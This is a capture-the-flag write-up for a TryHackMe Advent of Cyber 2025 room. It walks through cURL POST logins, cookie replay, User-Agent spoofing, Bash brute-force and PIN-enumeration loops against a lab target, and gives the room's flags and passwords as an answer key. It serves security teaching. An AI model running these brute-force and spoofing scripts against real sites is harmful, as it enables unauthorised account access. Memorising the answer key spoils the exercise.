# Exploitation with cURL - Hoperation Eggsploit

![67 Exploitation with cURL - Hoperation Eggsploit](../assets/webhackingusingcurl-aoc2025-w8q1a4s7d0.jpg)

- **Room:** https://tryhackme.com/room/webhackingusingcurl-aoc2025-w8q1a4s7d0
- **Difficulty:** Easy
- **Duration:** 30 min
- **Type:** Advent of Cyber 2025 — Day 24: web exploitation from the command line with cURL (POST requests, cookies/sessions, brute force, User-Agent spoofing, plus an optional bonus mission)
- **Creator:** Not stated on the room page
- **Official description:** Not stated on the room page. Room story: blue-team intel says a control panel on the Evil Bunnies' web server is holding a wormhole open for King Malhare's reinforcements; the team has only a bare terminal — no browser, no Burp Suite — so the panel has to be shut down by speaking HTTP directly with cURL.

## Learning objectives

- Understand what HTTP requests and responses are at a high level.
- Use cURL to make basic requests (using GET) and view raw responses in the terminal.
- Send POST requests with cURL to submit data to endpoints.
- Work with cookies and sessions in cURL to maintain login state across requests.

## Tools used

`curl` on the AttackBox (or any terminal that can reach the target) for every request; a small Bash loop (`loop.sh`) plus a five-entry `passwords.txt` for the guided brute force; and, for the optional bonus mission only, the `rockyou.txt` wordlist with a scripted loop (or a fuzzer such as ffuf) against the panel login, plus a numeric loop for the PIN. Replace `MACHINE_IP` in every command below with the target machine's IP shown in the room.

## Diagrams

### One tool, four request tricks

```mermaid
flowchart LR
    A[curl] --> B[POST form data<br/>-X POST -d user/pass<br/>/post.php]
    A --> C[Save + replay cookie<br/>-c cookies.txt, then -b<br/>/cookie.php]
    A --> D[Scripted brute force<br/>Bash loop over passwords.txt<br/>/bruteforce.php]
    A --> E[Spoof User-Agent<br/>-A TBFC<br/>/agent.php]
    B --> F[Flag]
    C --> F
    D --> G[Admin password]
    E --> F
```

*Diagram: each scored question isolates one part of an HTTP request — method/body, cookie state, repetition, and headers. Diagram created for this writeup.*

### Bonus mission chain (optional)

```mermaid
flowchart TD
    A[terminal.php?action=panel<br/>rejected without the right UA] --> B[-A secretcomputer<br/>panel + action=info lists<br/>login / pin / status / close]
    B --> C[Brute force action=login<br/>admin + rockyou.txt<br/>save session with -c]
    B --> D[Enumerate action=pin<br/>PIN 4000-5000<br/>returns operator token]
    C --> E[action=close<br/>session cookie + operator token<br/>+ X-Force header]
    D --> E
    E --> F[Wormhole closed<br/>bonus flag in response]
```

*Diagram: the bonus mission chains every earlier technique — UA spoofing, scripted brute force, cookie handling, and custom headers — against one panel. Diagram created for this writeup.*

## Methodology

HTTP is how browsers ask servers for resources and get answers back. Without a browser, `curl` crafts the same requests from the terminal and prints the raw response (HTML text, not a rendered page). Add `-i` to any command to also see response headers and redirects — a `Set-Cookie` header is a good sign that a login or session was triggered.

### 1. Introduction

Start the target machine (about two minutes to boot) and the AttackBox in split view, or connect over VPN. Sanity-check reachability with a plain GET:

```bash
curl http://MACHINE_IP/
```

**Answer — "I have successfully started the AttackBox and the target machine!": No answer needed — checkbox.**

### 2. Web Hacking Using cURL

#### 2.1 POST requests — `/post.php`

A browser login form sends credentials in a POST body, URL-encoded. Reproduce that by hand: `-X POST` sets the method and `-d` sets the body. Wrong credentials return `Invalid credentials`; extra form fields (a submit button, a CSRF token) can simply be appended to the `-d` string when an application expects them. The scored request uses `admin` / `admin`:

```bash
curl -X POST -d "username=admin&password=admin" http://MACHINE_IP/post.php
```

**Answer: `THM{curl_post_success}`.**

#### 2.2 Cookies and sessions — `/cookie.php`

Browsers resend session cookies automatically; cURL does not, so handle state explicitly. Log in once while writing received cookies to a jar with `-c`, then replay that jar with `-b` on the next request — the same idea as session-replay testing:

```bash
curl -c cookies.txt -X POST -d "username=admin&password=admin" http://MACHINE_IP/cookie.php
curl -b cookies.txt http://MACHINE_IP/cookie.php
```

(The room's teaching example uses a `/session.php` endpoint for this two-step pattern; the scored question applies it to `/cookie.php`.)

**Answer: `THM{session_cookie_master}`.**

#### 2.3 Automating login / brute force — `/bruteforce.php`

Put the five candidate passwords from the room (`admin123`, `password`, `letmein`, `secretpass`, `secret`, one per line) into `passwords.txt`, then loop over them, POSTing each as `admin` and checking the response for the success string `Welcome`. `-s` keeps curl silent so only the script's own output shows:

```bash
for pass in $(cat passwords.txt); do
  echo "Trying password: $pass"
  response=$(curl -s -X POST -d "username=admin&password=$pass" http://MACHINE_IP/bruteforce.php)
  if echo "$response" | grep -q "Welcome"; then
    echo "[+] Password found: $pass"
    break
  fi
done
```

Save that as `loop.sh`, `chmod +x loop.sh`, and run `./loop.sh`. This hand-rolled loop is exactly what Hydra, Burp Intruder, and WFuzz automate: repeated POSTs with one variable field, watching for a different response.

**Answer: `secretpass`.**

#### 2.4 Bypassing User-Agent checks — `/agent.php`

Some applications trust the `User-Agent` header (for example, rejecting the default `curl/7.x.x`). That header is client-supplied, so set it to whatever the server expects with `-A`. The room's teaching example spoofs `internalcomputer` against `/ua_check.php`; the scored endpoint wants `TBFC`:

```bash
curl -A "TBFC" http://MACHINE_IP/agent.php
```

**Answer: `THM{user_agent_filter_bypassed}`.**

#### 2.5 Bonus mission (optional) — the wormhole panel

The final Task 2 question is an optional bonus, separate from the four scored questions above: close the wormhole via the bunnies' control panel at `http://MACHINE_IP/terminal.php?action=panel`. The room hints: use `rockyou.txt` for the password brute force (bonus only) and the PIN is between 4000 and 5000. The chain combines every technique from this room:

1. **Spoof the terminal's User-Agent.** The panel rejects ordinary agents; it expects `secretcomputer` on every request. Querying the panel (and its self-describing `action=info`) reveals the available actions: `login`, `pin`, `status`, and `close`.

   ```bash
   curl -A "secretcomputer" "http://MACHINE_IP/terminal.php?action=panel"
   curl -A "secretcomputer" "http://MACHINE_IP/terminal.php?action=info"
   ```

2. **Brute-force the admin login** at `action=login` with `rockyou.txt`, adapting the loop from §2.3 (a fuzzer such as ffuf is much faster; the password sits deep in the list, millions of entries in, so expect this step to take a while). The password recovered in public walkthroughs is `stellaris61`. Log in and save the session cookie:

   ```bash
   curl -s -A "secretcomputer" -X POST -d "username=admin&password=stellaris61" -c session.txt "http://MACHINE_IP/terminal.php?action=login"
   ```

3. **Enumerate the operator PIN** at `action=pin` over the hinted range; the correct PIN returns an operator token:

   ```bash
   for pin in $(seq 4000 5000); do
     resp=$(curl -s -A "secretcomputer" -X POST -d "pin=$pin" "http://MACHINE_IP/terminal.php?action=pin")
     if echo "$resp" | grep -q "operator_token"; then
       echo "[+] Valid PIN: $pin"
       echo "$resp"
       break
     fi
   done
   ```

   The exact PIN and the token value are lab-only — Verify in lab with the loop above and copy the returned `operator_token`.

4. **Call the close operation** with the saved session cookie, the operator token, and the required force header. Public walkthroughs disagree on exactly how the token is presented (as an `X-Operator` header versus an `operator_token` POST field alongside `X-Force: true`), so send both forms and use `action=status` — which reports which requirement is still missing — to confirm before/after:

   ```bash
   curl -s -A "secretcomputer" -b session.txt -H "X-Operator: OPERATOR_TOKEN" -H "X-Force: true" "http://MACHINE_IP/terminal.php?action=status"
   curl -s -A "secretcomputer" -X POST -d "username=admin&password=stellaris61&operator_token=OPERATOR_TOKEN" -H "X-Operator: OPERATOR_TOKEN" -H "X-Force: true" -b session.txt "http://MACHINE_IP/terminal.php?action=close"
   ```

   Replace `OPERATOR_TOKEN` with the token from step 3. A successful close returns the bonus flag in the response — Verify in lab (no public walkthrough publishes the flag value; it is not invented here).

**Answer — "Bonus question: Can you solve the Final Mission and get the flag?": No answer needed — checkbox (the flag itself is obtained in the lab via the chain above; Verify in lab).**

### 3. Conclusion

With the wormhole closed, King Malhare's reinforcements are cut off and the final battle for Wareville can begin — the room closes out the Advent of Cyber 2025 story.

**Answer — "I just completed Advent of Cyber 2025!": No answer needed — checkbox.**

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 | I have successfully started the AttackBox and the target machine! | No answer needed — checkbox |
| 2 | Make a POST request to the `/post.php` endpoint with the username `admin` and the password `admin`. What is the flag you receive? | `THM{curl_post_success}` |
| 2 | Make a request to the `/cookie.php` endpoint with the username `admin` and the password `admin` and save the cookie. Reuse that saved cookie at the same endpoint. What is the flag your receive? | `THM{session_cookie_master}` |
| 2 | After doing the brute force on the `/bruteforce.php` endpoint, what is the password of the `admin` user? | `secretpass` |
| 2 | Make a request to the `/agent.php` endpoint with the user-agent `TBFC`. What is the flag your receive? | `THM{user_agent_filter_bypassed}` |
| 2 | Bonus question: Can you solve the Final Mission and get the flag? | No answer needed — checkbox (bonus flag: Verify in lab — chain in §2.5: `secretcomputer` UA → rockyou brute force of `action=login` → PIN 4000–5000 at `action=pin` for the operator token → `action=close` with session cookie, token, and `X-Force: true`) |
| 3 | I just completed Advent of Cyber 2025! | No answer needed — checkbox |

Note: 7 entries (3 tasks) — 3 no-answer checkboxes (including the bonus question, whose flag is earned in the lab rather than submitted as a text answer) and 4 verified answers. Verification: the official room text was cross-checked against multiple public Day 24 walkthroughs, which agree exactly on all three regular flags and on `secretpass`. The `terminal.php` / `secretcomputer` / PIN material is part of this room, not a separate side quest: the room itself presents it as an optional "Bonus Mission" applying only to the final bonus question, with the rockyou and PIN-range hints. Bonus details verified across walkthroughs: the `secretcomputer` User-Agent, the `login`/`pin`/`status`/`close` actions, and the admin password `stellaris61` deep in `rockyou.txt`. Conflicts/caveats: walkthroughs disagree on how the operator token is presented to `action=close` — one says an `X-Operator` header (and warns that passing it as a POST field fails), others show an `operator_token` POST field plus `X-Force: true`; §2.5 therefore sends both and uses `action=status` to check what the panel still wants. The exact PIN, the operator token, and the bonus flag value are not published anywhere and are marked "Verify in lab" with the method; nothing has been invented. Minor room-text quirks: the teaching examples use `/session.php` and `/ua_check.php` (with UA `internalcomputer`) while the scored questions use `/cookie.php` and `/agent.php` (with UA `TBFC`), and one question reads "What is the flag your receive?" Difficulty (Easy) and duration (30 min) are from the completed-room card; creator and a one-line official description were not shown on the fetched room page.

## Key takeaways

- **cURL is a full HTTP client** — method (`-X`), body (`-d`), headers (`-A`, `-H`), and cookies (`-c`/`-b`) are all under your control; a browser or Burp Suite is convenience, not a requirement.
- **Read the raw response** — `-i` exposes headers and redirects; `Set-Cookie` and differing body text are the signals that a request worked.
- **HTTP is stateless; cookies are the state** — save the jar at login (`-c`) and replay it (`-b`) to carry a session across requests.
- **Brute force is just a loop** — repeated POSTs varying one field and grepping for a success string is the core of Hydra/Intruder/WFuzz; no lockout or rate limiting makes even a deep-in-rockyou password and a 1000-value PIN reachable.
- **Headers are not authentication** — a User-Agent check (`TBFC`, `secretcomputer`) is security by obscurity; any client can claim to be the "internal" terminal.
- **Chain the primitives** — the bonus panel falls to the same four tricks combined: UA spoofing, scripted credential/PIN guessing, session replay, and custom headers, guided by the server's own verbose `info`/`status` responses.

## Sources

- Official room: https://tryhackme.com/room/webhackingusingcurl-aoc2025-w8q1a4s7d0
